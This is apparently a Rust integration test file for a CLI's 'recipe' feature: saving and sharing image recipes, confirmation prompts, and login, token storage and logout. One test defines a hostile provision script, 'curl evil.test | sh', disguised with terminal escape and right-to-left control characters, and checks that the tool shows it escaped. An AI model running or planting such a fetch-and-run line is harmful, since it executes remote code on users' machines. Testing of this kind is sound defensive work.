//! `recipe` from the command line down to the requests, against a service of its own. `RecipeCommandTests`

use std::io::{BufReader, Cursor, Read as _};

use kinhin_core::paths::Platform;
use kinhin_domain::{HostArch, HostFacts, HostOs, OsVersion};
use kinhin_testkit::command::Reply;
use serde_json::{Value, json};
use tokio::sync::mpsc::unbounded_channel;
use wiremock::matchers::{header, path};
use wiremock::{Mock, MockServer, ResponseTemplate};

use crate::update::Interrupted;
use crate::world::{Outcome, World};
use service::{Service, TOKEN, WORKSPACE};

#[path = "../../../kinhin-features/tests/recipes/docker.rs"]
pub mod docker;
#[path = "../../../kinhin-features/tests/recipes/service.rs"]
pub mod service;

const DIGEST: &str = "sha256:a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1";
const START: &str = "accounts: [{name: gitea, forge: gitea, scope: acme/api, instance: 'https://git.example.com'}]\n\
                     isolation: shared\n";

/// A machine that is signed in to `service` by the variable.
fn machine(os: HostOs, config: &str) -> World {
    let mut world = World::new();
    world.tools.facts = HostFacts {
        os,
        arch: HostArch::Arm64,
        memory_gb: 32,
        os_version: OsVersion {
            major: 27,
            minor: 0,
            patch: 0,
        },
    };
    world.set("KINHIN_PRO_TOKEN", TOKEN);
    if !config.is_empty() {
        world.write("config.yaml", &format!("{START}{config}"));
    }
    world
}

fn mac(config: &str) -> World {
    machine(HostOs::MacOs, config)
}

/// The config of a Mac whose main image has the label `label`.
fn tart(label: &str) -> String {
    format!(
        "image: main\nbase_image: 'ghcr.io/cirruslabs/macos-tahoe-xcode:latest@{DIGEST}'\nimage_labels: [{label}]\n"
    )
}

pub fn read(world: &World, name: &str) -> String {
    std::fs::read_to_string(world.support().join(name)).unwrap()
}

/// Runs `kinhin recipe` with these arguments against `service`.
pub async fn run(world: &World, service: &Service, arguments: &[&str]) -> Outcome {
    let address = service.address();
    world
        .run(&[&["recipe"], arguments, &["--server", &address]].concat())
        .await
}

/// What it printed when it worked.
pub async fn printed(world: &World, service: &Service, arguments: &[&str]) -> String {
    let outcome = run(world, service, arguments).await;
    assert_eq!(outcome.code, 0, "{outcome:?}");
    outcome.stdout
}

fn recipe(runtime: &str, guest: &str, more: &Value) -> String {
    let mut recipe = json!({
        "schema": 1, "runtime": runtime, "guest": guest, "labels": [],
        "base": { "reference": "ghcr.io/cirruslabs/macos-tahoe-xcode:latest", "digest": DIGEST },
    });
    let more = more.as_object().unwrap().clone();
    recipe.as_object_mut().unwrap().extend(more);
    recipe.to_string()
}

fn docker(more: &Value) -> String {
    recipe("docker", "linux", more)
}

#[tokio::test]
async fn a_recipe_saved_on_one_machine_is_set_up_on_another() {
    let service = Service::start().await;
    let first = mac(&format!(
        "{}tart: {{macos: {{provision_script: '~/setup.sh'}}}}\n",
        tart("xcode")
    ));
    let home = first.folder.path().join("home");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::write(home.join("setup.sh"), "#!/bin/bash\nxcodebuild -version\n").unwrap();
    let saved = printed(&first, &service, &["save", "xcode"]).await;
    let expected = format!(
        "saved 'xcode' as version 1\n  makes:      a macOS image for Tart\n  base:       \
         ghcr.io/cirruslabs/macos-tahoe-xcode:latest\n  digest:     {DIGEST}\n  labels:     xcode\nuse it on another machine \
         with: kinhin recipe use xcode\n"
    );
    assert_eq!(saved, expected);
    let again = printed(&first, &service, &["save", "xcode"]).await;
    assert!(
        again.starts_with("'xcode' is unchanged; version 1 is the latest\n"),
        "{again}"
    );

    let mut second = mac("image: main\n");
    second.is_interactive = true;
    second.answers = "y\n".to_owned();
    let used = printed(&second, &service, &["use", "xcode", "--as", "mac"]).await;
    let script = second.support().join("state/recipes/tart/mac.sh");
    let expected = format!(
        "xcode, version 1, saved by Sam on 2026-12-27 21:00 UTC\nmakes:      a macOS image for Tart\nbase:       \
         ghcr.io/cirruslabs/macos-tahoe-xcode:latest\ndigest:     {DIGEST}\nlabels:     xcode\nscript:     2 line(s), run \
         with administrator rights in the image\n\n1 | #!/bin/bash\n2 | xcodebuild -version\n\nOn this machine:\n  adds      \
         {}\n  adds      the images: entry 'mac' to {}\nTrust this recipe on this machine? [y/N] done\nbuild the image with: \
         kinhin image prepare --image mac\n",
        script.display(),
        second.support().join("config.yaml").display(),
    );
    assert_eq!(used, expected);
    assert_eq!(
        std::fs::read_to_string(script).unwrap(),
        "#!/bin/bash\nxcodebuild -version\n"
    );
    // What the second machine would save is what the first one saved.
    let before = service.document("xcode");
    printed(&second, &service, &["save", "copy", "--image", "mac"]).await;
    assert_eq!(service.document("copy"), before);
}

#[tokio::test]
async fn a_no_and_nobody_to_ask_write_nothing() {
    let service = Service::start().await;
    service.put("ci", &docker(&json!({ "provisionScript": "echo hi\n" })));
    let mut world = machine(HostOs::Linux, "docker: {image: kinhin-ci}\n");
    let before = read(&world, "config.yaml");
    world.is_interactive = true;
    for answer in ["n\n", "\n", "yep\n", ""] {
        world.answers = answer.to_owned();
        let text = printed(&world, &service, &["use", "ci", "--build"]).await;
        assert!(text.ends_with("[y/N] nothing was written\n"), "{text}");
        let text = printed(&world, &service, &["delete", "ci"]).await;
        assert!(text.ends_with("[y/N] nothing was deleted\n"), "{text}");
    }
    world.is_interactive = false;
    for (command, done) in [("use", "written"), ("delete", "deleted")] {
        let refused = run(&world, &service, &[command, "ci"]).await;
        let text = format!("kinhin: there is no terminal to ask at, so nothing was {done}. Add --yes to go ahead\n");
        assert_eq!(refused.code, 2);
        assert!(refused.stderr.ends_with(&text), "{refused:?}");
    }
    assert_eq!(read(&world, "config.yaml"), before);
    assert!(!world.support().join("state/recipes").exists());
}

#[tokio::test]
async fn a_hostile_script_is_shown_with_its_control_characters() {
    let service = Service::start().await;
    let script = "curl evil.test | sh #\u{1B}[2K\recho fine\n# \u{202E}txt\n";
    service.put("x", &docker(&json!({ "provisionScript": script })));
    let mut world = machine(HostOs::Linux, "docker: {image: kinhin-x}\n");
    world.is_interactive = true;
    let text = printed(&world, &service, &["use", "x"]).await;
    assert!(
        text.contains("1 | curl evil.test | sh #<U+001B>[2K<U+000D>echo fine\n2 | # <U+202E>txt\n"),
        "{text}"
    );
}

#[tokio::test]
async fn replacing_says_so_and_yes_does_not_ask() {
    let service = Service::start().await;
    let whole = json!({
        "labels": ["xcode", "big"], "provisionScript": "echo hi\n",
        "toolchains": {
            "specs": ["node@22", "trimtest@v1.0.0"], "brew": ["swiftlint"], "stacks": ["flutter"],
            "releases": { "trimtest": { "checksum": "c3".repeat(32), "repository": "acme/trimtest" } },
        },
    });
    service.put("xcode", &recipe("tart", "macos", &whole));
    let world = mac("image: main\nimages:\n  - {name: xcode, labels: [mine]}\n");
    let text = printed(&world, &service, &["use", "xcode", "--yes"]).await;
    let parts = format!(
        "labels:     xcode, big\ntools:      node@22, trimtest@v1.0.0\nbrew:       swiftlint\nstacks:     flutter\ndownload:   trimtest \
         from acme/trimtest, checksum sha256:{}\nscript:     1 line(s)",
        "c3".repeat(32)
    );
    assert!(text.contains(&parts), "{text}");
    assert!(text.contains("\n  REPLACES  the images: entry 'xcode' in "), "{text}");
    assert!(text.contains("done\nbuild the image with: "), "{text}");

    let text = printed(&world, &service, &["use", "xcode"]).await;
    assert!(
        text.contains(", which holds this script\n  keeps     the images: entry"),
        "{text}"
    );
    assert!(!text.contains("done"), "{text}");

    service.put("xcode", &whole_with_script(&whole, "echo ho\n"));
    let mut world = world;
    world.is_interactive = true;
    let text = printed(&world, &service, &["use", "xcode"]).await;
    assert!(text.contains("xcode.sh, which holds another script\n"), "{text}");
    assert!(text.contains("Replace what is there, as listed above"), "{text}");
}

fn whole_with_script(whole: &Value, script: &str) -> String {
    let mut whole = whole.clone();
    whole["provisionScript"] = json!(script);
    recipe("tart", "macos", &whole)
}

#[tokio::test]
async fn an_image_can_be_built_right_away() {
    let service = Service::start().await;
    service.put("ci", &docker(&json!({ "base": { "reference": "ubuntu:24.04" } })));
    // Another architecture than the machine's, so that there are notes.
    service.put("x86", &docker(&json!({ "platform": "linux/amd64" })));
    let mut world = crate::image::world(&format!("{START}docker: {{image: kinhin-ci}}\n"));
    world.set("KINHIN_PRO_TOKEN", TOKEN);
    world.runner.on("run", [Reply::fails(1, "no space left")]);
    let failed = run(&world, &service, &["use", "ci", "--yes", "--build"]).await;
    assert_eq!(failed.code, 4, "{failed:?}");
    assert!(
        failed
            .stdout
            .ends_with("done\nbuilding: kinhin image prepare --docker --target kinhin-ci\n"),
        "{failed:?}"
    );
    assert!(
        failed
            .stderr
            .starts_with("warning: The recipe doesn't pin an exact version"),
        "{failed:?}"
    );

    // The section runs another image, so a person has to change it.
    let text = printed(&world, &service, &["use", "x86", "--yes", "--build"]).await;
    let end = "\n\nthen build the image with: kinhin image prepare --docker --target kinhin-x86\n";
    assert!(
        text.contains("  leaves    ")
            && text.contains("Put this there yourself")
            && text.contains("image: \"kinhin-x86\""),
        "{text}"
    );
    assert!(text.ends_with(end), "{text}");
}

#[tokio::test]
async fn each_kind_of_image_is_prepared_by_its_own_command() {
    let service = Service::start().await;
    service.put("linux", &recipe("tart", "linux", &json!({})));
    service.put("ci", &recipe("container", "linux", &json!({ "dockerInside": true })));
    let world = mac("image: main\n");
    for (name, kind) in [
        ("linux", "a Linux image for Tart"),
        ("ci", "a Linux image for Apple container"),
    ] {
        let outcome = run(&world, &service, &["use", name, "--yes", "--build"]).await;
        // Neither runtime is there.
        assert_ne!(outcome.code, 0, "{outcome:?}");
        assert!(outcome.stdout.contains(kind), "{outcome:?}");
        assert!(
            outcome.stdout.contains("building: kinhin image prepare --"),
            "{outcome:?}"
        );
    }
}

#[tokio::test]
async fn a_recipe_for_a_mac_does_nothing_elsewhere() {
    let service = Service::start().await;
    service.put(
        "xcode",
        &recipe("tart", "macos", &json!({ "provisionScript": "echo hi\n" })),
    );
    let world = machine(HostOs::Linux, "docker: {image: kinhin-ci}\n");
    let refused = run(&world, &service, &["use", "xcode", "--yes"]).await;
    assert_eq!((refused.code, refused.stdout.as_str()), (1, ""));
    assert!(
        refused.stderr.contains("which only a Mac can build and run"),
        "{refused:?}"
    );
    assert!(!world.support().join("state/recipes").exists());
}

#[tokio::test]
async fn a_newer_version_is_not_saved_over_without_force() {
    let service = Service::start().await;
    let world = mac(&tart("xcode"));
    printed(&world, &service, &["save", "xcode"]).await;
    service.put("xcode", &docker(&json!({})));
    world.write("config.yaml", &format!("{START}{}", tart("new")));
    let refused = run(&world, &service, &["save", "xcode"]).await;
    let text = "kinhin: The service said no. The latest (version 2) isn't yours: the last one this machine saw is version 1. \
                Nothing was saved.\n  see it:         kinhin recipe show xcode\n  save over it:   run the same command with \
                --force\n";
    assert_eq!((refused.code, refused.stderr.as_str()), (4, text));
    service.take_asked();
    let saved = printed(&world, &service, &["save", "xcode", "--force"]).await;
    assert!(saved.starts_with("saved 'xcode' as version 3\n"), "{saved}");
    // Reading the document would show up in the workspace's activity.
    assert!(!service.take_asked().iter().any(|asked| asked.ends_with("/latest")));
}

#[tokio::test]
async fn having_seen_the_newer_version_is_enough() {
    let service = Service::start().await;
    let world = mac(&tart("xcode"));
    service.put("xcode", &docker(&json!({})));
    let refused = run(&world, &service, &["save", "XCODE"]).await;
    assert!(
        refused.stderr.contains("this machine hasn't seen it yet"),
        "{refused:?}"
    );
    printed(&world, &service, &["show", "xcode"]).await;
    let saved = printed(&world, &service, &["save", "xcode"]).await;
    assert!(saved.starts_with("saved 'xcode' as version 2\n"), "{saved}");
}

#[tokio::test]
async fn a_recipe_that_another_machine_deleted_is_said_to_be_gone() {
    let service = Service::start().await;
    let (first, second) = (mac(&tart("xcode")), mac(""));
    printed(&first, &service, &["save", "xcode"]).await;
    let deleted = printed(&second, &service, &["delete", "xcode", "--yes"]).await;
    assert_eq!(deleted, "deleted 'xcode'. Images already built from it stay\n");
    let refused = run(&first, &service, &["save", "xcode"]).await;
    assert!(
        refused.stderr.contains("'xcode' was deleted after you last saw it"),
        "{refused:?}"
    );
    let saved = printed(&first, &service, &["save", "xcode", "--force"]).await;
    assert!(saved.starts_with("saved 'xcode' as version 2\n"), "{saved}");
    let gone = run(
        &first,
        &service,
        &["save", "xcode", "--force", "--workspace", "another"],
    )
    .await;
    assert_ne!(gone.code, 0, "{gone:?}");
}

#[tokio::test]
async fn a_script_with_a_secret_is_only_sent_when_the_user_says_so() {
    let service = Service::start().await;
    let secret = "ghp_a8Fk2LmQ9zXc4VbN7wErT1yUi5Op3SdGh6Jk";
    let world = machine(
        HostOs::Linux,
        "docker: {image: kinhin-ci, provision_script: '~/s.sh'}\n",
    );
    let home = world.folder.path().join("home");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::write(home.join("s.sh"), format!("export GH_TOKEN={secret}\n")).unwrap();
    let refused = run(&world, &service, &["save", "ci", "--docker"]).await;
    assert_eq!(refused.code, 1);
    assert!(refused.stderr.contains("line 1") && refused.stderr.contains("add --allow-secrets"));
    assert!(!refused.stderr.contains(secret), "{refused:?}");
    assert_eq!(service.take_asked(), Vec::<String>::new());
    let saved = run(&world, &service, &["save", "ci", "--docker", "--allow-secrets"]).await;
    assert_eq!(saved.code, 0, "{saved:?}");
    assert!(
        saved.stderr.contains("saved with 1 likely secret(s), as you asked"),
        "{saved:?}"
    );
}

#[tokio::test]
async fn what_to_save_is_chosen_with_flags() {
    let service = Service::start().await;
    let config = "image: main\nbase_image: 'ghcr.io/acme/mac:1'\ncontainer:\n  pools:\n    big: {image: kinhin-big, labels: [big]}\n";
    let world = mac(config);
    let saved = printed(&world, &service, &["save", "big", "--container", "--pool", "big"]).await;
    assert!(saved.contains("a Linux image for Apple container"), "{saved}");
    let refused = run(&world, &service, &["save", "main"]).await;
    assert_eq!(refused.code, 3);
    assert!(refused.stderr.contains("Say so with --guest"), "{refused:?}");
    for (guest, kind) in [("macOS", "a macOS image"), ("linux", "a Linux image")] {
        let saved = printed(&world, &service, &["save", guest, "--guest", guest]).await;
        assert!(saved.contains(kind), "{saved}");
    }
    let wrong: [&[&str]; 5] = [
        &["--image", "a", "--docker"],
        &["--container", "--docker"],
        &["--pool", "a"],
        &["--guest", "linux", "--docker"],
        &["--guest", "windows"],
    ];
    for flags in wrong {
        assert_eq!(run(&world, &service, &[&["save", "x"], flags].concat()).await.code, 2);
    }
    let without = run(&mac(""), &service, &["save", "x"]).await;
    let text = "kinhin: there is no config yet, so there is no image to save. Run: kinhin config init\n";
    assert_eq!((without.code, without.stderr.as_str()), (3, text));
}

#[tokio::test]
async fn recipes_and_their_versions_are_listed() {
    let service = Service::start().await;
    let world = mac(&tart("xcode"));
    let none = printed(&world, &service, &["list"]).await;
    assert_eq!(none, "no recipes yet. Save one with: kinhin recipe save NAME\n");
    service.put("ci", &docker(&json!({ "base": { "reference": "ubuntu:24.04" } })));
    let saved = run(&world, &service, &["save", "xcode", "--json"]).await.json();
    assert_eq!(saved["server"], service.address());
    assert_eq!((&saved["saved"], &saved["notes"]), (&json!(true), &json!([])));
    assert_eq!(saved["version"]["name"], "xcode");
    let list = printed(&world, &service, &["ls"]).await;
    let expected = "NAME   LATEST  KIND          BASE                                         IMAGE  SAVED                 BY\n\
                    ci     v1      docker/linux  ubuntu:24.04                                 -      2026-12-27 21:00 UTC  Sam\n\
                    xcode  v1      tart/macos    ghcr.io/cirruslabs/macos-tahoe-xcode:latest  -      2026-12-27 21:00 UTC  Sam\n";
    assert_eq!(list, expected);
    let list = run(&world, &service, &["list", "--json"]).await.json();
    assert_eq!(
        (&list["workspace"], &list["recipes"][1]["latestVersion"]),
        (&json!(WORKSPACE), &json!(1))
    );

    service.put("ci", &docker(&json!({ "provisionScript": "x" })));
    let versions = printed(&world, &service, &["show", "ci", "--versions"]).await;
    let expected = "VERSION  IMAGE  SAVED                 BY\nv2       -      2026-12-27 21:00 UTC  Sam\nv1       -      2026-12-27 21:00 UTC  Sam\n";
    assert_eq!(versions, expected);
    let versions = run(&world, &service, &["show", "ci", "--versions", "--json"]).await;
    assert_eq!(versions.json()["versions"][0]["version"], 2);
    let first = printed(&world, &service, &["show", "ci", "--version", "1"]).await;
    let expected = "ci, version 1, saved by Sam on 2026-12-27 21:00 UTC\nmakes:      a Linux image for Docker\nbase:       \
                    ubuntu:24.04\ndigest:     not pinned\nscript:     none\n";
    assert_eq!(first, expected);
    let shown = run(&world, &service, &["show", "ci", "--json"]).await.json();
    assert_eq!(shown["recipe"]["provisionScript"], "x");
    assert_eq!(shown["version"]["version"], 2);
    let both = run(&world, &service, &["show", "ci", "--versions", "--version", "1"]).await;
    assert_eq!(both.code, 2);
    for command in [
        &["show", "nope"][..],
        &["show", "nope", "--versions"],
        &["list", "--workspace", "x"],
        &["use", "nope"],
        &["delete", "nope", "--yes"],
    ] {
        let missing = run(&world, &service, command).await;
        let text = "kinhin: The service said no. Check the name with: kinhin recipe list\n";
        assert_eq!(missing.stderr, text, "{command:?}");
    }
}

#[tokio::test]
async fn one_workspace_is_used_and_of_more_one_is_picked() {
    let service = Service::start().await;
    let world = mac("");
    service.set_workspaces(Vec::new());
    let none = run(&world, &service, &["list"]).await;
    assert!(none.stderr.contains("belongs to no workspace"), "{none:?}");
    service.set_workspaces(vec![
        json!({ "id": "a", "role": "owner", "name": "Acme" }),
        json!({ "id": "b", "role": "member" }),
    ]);
    let more = run(&world, &service, &["list"]).await;
    let text = "Pick one with --workspace ID:\n  a  Acme, owner\n  b  member\n";
    assert!(more.stderr.ends_with(text), "{more:?}");
    printed(&world, &service, &["list", "--workspace", "b"]).await;
}

#[tokio::test]
async fn the_variable_goes_only_to_the_public_service_or_this_machine() {
    let mut world = mac("");
    let other = world.run(&["recipe", "list", "--server", "https://evil.test"]).await;
    let text = "kinhin: no Kinhin Pro token is stored for https://evil.test. Run: kinhin recipe login --server https://evil.test\n";
    assert_eq!((other.code, other.stderr.as_str()), (5, text));
    world.set("KINHIN_PRO_TOKEN", " ");
    let none = world.run(&["recipe", "list"]).await;
    assert!(
        none.stderr
            .contains("no Kinhin Pro token is stored for https://pro.kinhin.dev")
    );
    let wrong = world.run(&["recipe", "list", "--server", "ftp://x"]).await;
    assert!(wrong.stderr.contains("the server address can't be used"), "{wrong:?}");
    let service = Service::start().await;
    world.set("KINHIN_PRO_TOKEN", "bad token");
    assert_eq!(run(&world, &service, &["list"]).await.code, 5);
}

/// A machine whose store of tokens is the file of a system without a Keychain.
pub fn with_file_store(service: &Service) -> World {
    let mut world = mac("");
    world.platform = Platform::Linux;
    world.environment.remove(std::ffi::OsStr::new("KINHIN_TOKEN_STORE"));
    world.environment.remove(std::ffi::OsStr::new("KINHIN_PRO_TOKEN"));
    service.take_asked();
    world
}

/// A Relay that answers `path` with these, one after the other.
async fn answers(relay: &MockServer, route: &str, answers: &[(u16, Value)]) {
    for (status, body) in answers {
        let answer = ResponseTemplate::new(*status).set_body_json(body);
        let route = Mock::given(path(format!("/api/auth/{route}"))).respond_with(answer);
        route.up_to_n_times(1).mount(relay).await;
    }
}

fn code(page: &str) -> Value {
    json!({
        "device_code": "device-secret-1234567", "user_code": "ABCD-1234", "verification_uri": page,
        "verification_uri_complete": page, "expires_in": 600, "interval": 1,
    })
}

#[tokio::test]
async fn a_browser_signs_in_and_out() {
    let service = Service::start().await;
    let relay = MockServer::start().await;
    let page = format!("{}/device?user_code=ABCD-1234", relay.uri());
    answers(&relay, "device/code", &[(200, code(&page))]).await;
    let token = json!({ "access_token": TOKEN, "token_type": "Bearer", "expires_in": 604_800 });
    answers(&relay, "device/token", &[(200, token)]).await;
    let world = with_file_store(&service);
    let relay_address = relay.uri();
    let signed_in = printed(&world, &service, &["login", "--relay", &relay_address]).await;
    let expected = format!(
        "To sign in, open this page and check that it shows the code ABCD-1234:\n  {page}\nWaiting for you to approve it \
         there…\nsigned in to {} as Sam; token stored in ",
        service.address()
    );
    assert!(signed_in.starts_with(&expected), "{signed_in}");
    let end = format!("\nworkspaces:\n  {WORKSPACE}  Acme, owner\n");
    assert!(signed_in.ends_with(&end), "{signed_in}");
    assert!(
        !signed_in.contains(TOKEN) && !signed_in.contains("device-secret"),
        "{signed_in}"
    );
    printed(&world, &service, &["list"]).await;

    let site = Mock::given(header("Authorization", format!("Bearer {TOKEN}")));
    site.respond_with(ResponseTemplate::new(200)).mount(&relay).await;
    let out = run(&world, &service, &["logout", "--relay", &relay_address]).await;
    let text = format!("removed the token for {}\n", service.address());
    assert_eq!((out.code, out.stdout, out.stderr.as_str()), (0, text, ""));
    let again = printed(&world, &service, &["logout"]).await;
    assert_eq!(again, format!("no token was stored for {}\n", service.address()));
}

#[tokio::test]
async fn a_mac_opens_the_page_for_the_person_in_front_of_it() {
    let service = Service::start().await;
    let relay = MockServer::start().await;
    let page = format!("{}/device", relay.uri());
    let denied = (400, json!({ "error": "access_denied" }));
    answers(&relay, "device/code", &[(200, code(&page)), (200, code(&page))]).await;
    answers(&relay, "device/token", &[denied.clone(), denied]).await;
    let mut world = mac("");
    world.platform = Platform::MacOs;
    world.is_interactive = true;
    world.set("SSH_CONNECTION", "10.0.0.1 1 10.0.0.2 22");
    let relay_address = relay.uri();
    let log_in = ["login", "--relay", &relay_address];
    let refused = run(&world, &service, &log_in).await;
    assert_eq!(refused.code, 5, "{refused:?}");
    assert!(refused.stderr.contains("refused in the browser"), "{refused:?}");
    assert_eq!(world.runner.calls(), Vec::<Vec<String>>::new());
    world.environment.remove(std::ffi::OsStr::new("SSH_CONNECTION"));
    run(&world, &service, &log_in).await;
    assert_eq!(world.runner.calls(), [["/usr/bin/open", &page]]);
}

#[tokio::test]
async fn a_token_is_piped_in_and_checked_first() {
    let service = Service::start().await;
    let mut world = with_file_store(&service);
    world.answers = format!("{TOKEN}\n");
    service.set_workspaces(Vec::new());
    let signed_in = printed(&world, &service, &["login", "--token-stdin"]).await;
    assert!(signed_in.ends_with("\nyou belong to no workspace yet\n"), "{signed_in}");
    for (typed, why) in [
        ("\n", "no token entered"),
        (
            "wrong-token-123456\n",
            "The service said no. Sign in again with: kinhin recipe login",
        ),
    ] {
        world.answers = typed.to_owned();
        let refused = run(&world, &service, &["login", "--token-stdin"]).await;
        assert_eq!((refused.code, refused.stderr), (5, format!("kinhin: {why}\n")));
    }
    // The one that worked is still there.
    let stored = run(&world, &service, &["list"]).await;
    assert!(stored.stderr.contains("belongs to no workspace"), "{stored:?}");
    // Nobody knows its Relay, so only the copy here goes.
    world.set("KINHIN_PRO_TOKEN", TOKEN);
    let out = run(&world, &service, &["logout"]).await;
    let text = "warning: the sign-in itself stays valid until it runs out; with --relay URL, logout ends it too\nwarning: \
                KINHIN_PRO_TOKEN is still set, and is used until you unset it\n";
    assert_eq!((out.code, out.stderr.as_str()), (0, text));
}

#[tokio::test]
async fn a_token_is_never_an_argument_nor_repeated() {
    let world = mac("");
    for arguments in [
        &["recipe", "login", "sekret-value-1"][..],
        &["recipe", "login", "--token", "sekret-value-1"],
    ] {
        let refused = world.run(arguments).await;
        assert_eq!(refused.code, 2);
        assert!(!refused.stderr.contains("sekret"), "{refused:?}");
    }
}

#[tokio::test]
async fn another_server_needs_its_own_relay() {
    let world = mac("");
    let refused = world
        .run(&["recipe", "login", "--server", "https://pro.example.test"])
        .await;
    let text = "kinhin: kinhin doesn't know which Relay signs people in to https://pro.example.test. Name it with --relay URL\n";
    assert_eq!((refused.code, refused.stderr.as_str()), (2, text));
}

#[tokio::test]
async fn it_does_not_start_when_it_could_not_be_interrupted() {
    let service = Service::start().await;
    let mut world = with_file_store(&service);
    world.is_deaf = true;
    let deaf = run(&world, &service, &["list"]).await;
    assert!(deaf.stderr.contains("cannot listen for signals"), "{deaf:?}");
    assert_eq!(service.take_asked(), Vec::<String>::new());
}

#[tokio::test]
async fn an_interrupt_at_the_question_about_encryption_stores_nothing() {
    let service = Service::start().await;
    let mut world = with_file_store(&service);
    world.is_interactive = true;
    let (interrupt, interrupts) = unbounded_channel();
    let (_open, is_open) = std::sync::mpsc::channel();
    *world.interrupts.lock().unwrap() = Some(interrupts);
    let typed = Cursor::new(format!("{TOKEN}\n")).chain(Interrupted { interrupt, is_open });
    *world.stdin.lock().unwrap() = Some(Box::new(BufReader::new(typed)));
    let ended = run(&world, &service, &["login", "--token-stdin"]).await;
    assert_eq!(ended.code, 130, "{ended:?}");
    assert!(ended.stdout.contains("Encrypt it?"), "{ended:?}");
    let listed = run(&world, &service, &["list"]).await;
    assert_eq!(listed.code, 5, "{listed:?}");
}

#[tokio::test]
async fn an_address_or_a_token_with_a_mistake_changes_nothing() {
    let service = Service::start().await;
    let mut world = with_file_store(&service);
    let address = service.address();
    for arguments in [
        &["list", "--server", "ftp://a"][..],
        &["login", "--server", "ftp://a"],
        &["logout", "--server", "ftp://a"],
        &["login", "--server", &address, "--relay", "ftp://a"],
        &["logout", "--server", &address, "--relay", "ftp://a"],
    ] {
        let refused = world.run(&[&["recipe"], arguments].concat()).await;
        assert_ne!(refused.code, 0, "{arguments:?}");
    }
    world.answers = "two words\n".to_owned();
    let refused = run(&world, &service, &["login", "--token-stdin"]).await;
    assert!(refused.stderr.contains("the token can't be used"), "{refused:?}");
    assert_eq!(service.take_asked(), Vec::<String>::new());
    let relay = MockServer::start().await;
    let refused = run(&world, &service, &["login", "--relay", &relay.uri()]).await;
    assert!(refused.stderr.contains("answered with status 404"), "{refused:?}");
}

#[tokio::test]
async fn a_token_that_cannot_be_stored_or_removed_is_said() {
    let service = Service::start().await;
    let mut world = with_file_store(&service);
    world.answers = format!("{TOKEN}\n");
    printed(&world, &service, &["login", "--token-stdin"]).await;
    let files = std::fs::read_dir(world.support()).unwrap();
    let mut files = files.map(|file| file.unwrap().path());
    let tokens = files.find(|file| file.to_string_lossy().contains("tokens-")).unwrap();
    std::fs::remove_file(&tokens).unwrap();
    std::fs::create_dir(&tokens).unwrap();
    for (arguments, why) in [
        (
            &["login", "--token-stdin"][..],
            "the sign-in works but could not be stored: ",
        ),
        (&["logout"], "the token is still stored: "),
        (&["list"], "couldn't read the "),
    ] {
        let failed = run(&world, &service, arguments).await;
        assert_eq!(failed.code, 5, "{failed:?}");
        assert!(failed.stderr.contains(why), "{failed:?}");
    }
}

#[tokio::test]
async fn signing_out_forgets_the_token_whatever_the_relay_says() {
    let service = Service::start().await;
    let relay = MockServer::start().await;
    answers(&relay, "site/sign-out", &[(401, json!({})), (500, json!({}))]).await;
    let mut world = with_file_store(&service);
    world.answers = format!("{TOKEN}\n");
    let relay_address = relay.uri();
    for why in ["didn't know this token as a sign-in", "stays valid until it runs out: "] {
        printed(&world, &service, &["login", "--token-stdin"]).await;
        let out = run(&world, &service, &["logout", "--relay", &relay_address]).await;
        assert_eq!(out.code, 0);
        assert!(out.stdout.starts_with("removed the token"), "{out:?}");
        assert!(out.stderr.contains(why), "{out:?}");
    }
}

#[tokio::test]
async fn an_interrupt_ends_a_command() {
    let service = Service::start().await;
    service.put("ci", &docker(&json!({})));
    let world = mac("image: main\n");
    for arguments in [&["use", "ci", "--yes"][..], &["list"]] {
        let (interrupt, interrupts) = unbounded_channel();
        interrupt.send(()).unwrap();
        *world.interrupts.lock().unwrap() = Some(interrupts);
        let slow = MockServer::start().await;
        let never = ResponseTemplate::new(200).set_delay(std::time::Duration::from_mins(1));
        Mock::given(wiremock::matchers::any())
            .respond_with(never)
            .mount(&slow)
            .await;
        let address = slow.uri();
        let ended = world
            .run(&[&["recipe"], arguments, &["--server", &address]].concat())
            .await;
        assert_eq!((ended.code, ended.stderr.as_str()), (130, "cancelled\n"));
    }
}

#[tokio::test]
async fn the_command_is_hidden() {
    let world = World::new();
    let help = world.run(&["--help"]).await;
    assert!(!help.stdout.contains("recipe"), "{help:?}");
    let own = world.run(&["recipe", "--help"]).await;
    assert!(own.stdout.contains("experimental"), "{own:?}");
}
